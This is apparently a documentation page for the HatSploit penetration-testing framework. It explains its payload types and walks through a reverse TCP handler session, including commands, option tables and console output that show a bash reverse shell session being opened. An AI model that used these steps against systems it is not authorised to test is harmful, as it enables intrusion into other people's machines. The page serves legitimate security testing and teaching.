## About Payloads

HatSploit payloads intended to be sent to the target after successful module execution, if a module has the ability to send payloads. Payloads has three types - `one_side`, `reverse_tcp` and `bind_tcp`.

* `one_side` - payload intended to be sent to the target with no response.
* `reverse_tcp` - payload intended to be sent to the target with expected response in form of reverse tcp connection.
* `bind_tcp` - payload intended to be sent to the target, and the handler knows that it should connect to the executed payload.

Also, payloads have two categories - `stager` and `single`.

* `stager` (staged payload) - executable files should be sent through send methods, which means that stagers touch the disk.
* `single` (single payload) - just one line command should be sent, which means that singles does not touch the disk.

For learning how to write HatSploit payloads: [[Writing Payloads]]

## Using Payload

For using payload with a module, you should not use the `use` command or something like this, just do `set PAYLOAD <payload|number>` if the module has a `PAYLOAD` option available (get a list of module options - `show options`).

**NOTE:** You can set the payload by its number from `search` or `show` lists.

```
(hsf)> use exploit/generic/handler/reverse_tcp
(hsf: exploit: Reverse TCP Handler)> set payload unix/generic/bash_reverse_tcp
[i] PAYLOAD ==> unix/generic/bash_reverse_tcp
(hsf: exploit: Reverse TCP Handler)> show options
 
Module Options (exploit/generic/handler/reverse_tcp):
 
    Option     Value                            Required    Description                           
    ------     -----                            --------    -----------                           
    BLINDER    no                               yes         Use Blinder.                          
    LHOST      0.0.0.0                          yes         Local host to listen on.              
    LPORT      8888                             yes         Local port to listen on.              
    PAYLOAD    unix/generic/bash_reverse_tcp    yes         Payload to use.                       
    SRVHOST    0.0.0.0                          yes         Local host to start TCP server on.    
    SRVPORT    8888                             yes         Local port to start TCP server on.    
 
 
Payload Options (unix/generic/bash_reverse_tcp):
 
    Option    Value           Required    Description           
    ------    -----           --------    -----------           
    CBHOST    192.168.1.95    yes         Connect-back host.    
    CBPORT    8888            yes         Connect-back port.    
 
(hsf: exploit: Reverse TCP Handler)>
```

As we can see, the module has a pre-configured payload in it - `unix/generic/bash_reverse_tcp`. `unix/generic/bash_reverse_tcp` - a payload that intended to be sent to the target after getting a reverse shell connection.

As you can see, the payload has its own options, they can be set by using the `set` command (like module options).

```
Payload Options (unix/generic/bash_reverse_tcp):
 
    Option    Value           Required    Description           
    ------    -----           --------    -----------           
    CBHOST    192.168.1.95    yes         Connect-back host.    
    CBPORT    8888            yes         Connect-back port.
```

Let's run this module and wait for reverse shell connections after the connection will be accepted, the module will send our configured payload to a target.

```
(hsf: exploit: Reverse TCP Handler)> run -j

[*] Starting TCP listener on port 8888...
[*] Establishing connection (127.0.0.1:49506 -> 0.0.0.0:8888)...
[*] Sending command payload stage...  
[*] Starting TCP listener on port 8888...
[*] Establishing connection (192.168.1.95:49507 -> 0.0.0.0:8888)...
[+] Shell session 0 opened at 2021-12-18 15:05:23 CET!
[+] Exploit module completed!         
(hsf: exploit: Reverse TCP Handler)>
```

As you can see, after the payload has been sent, session `0` was opened. This is an example of the `reverse_tcp` payload, it just sent a reverse TCP connection and HatSploit handled it and saved it as a session.

Learn about sessions - [[Sessions Management]]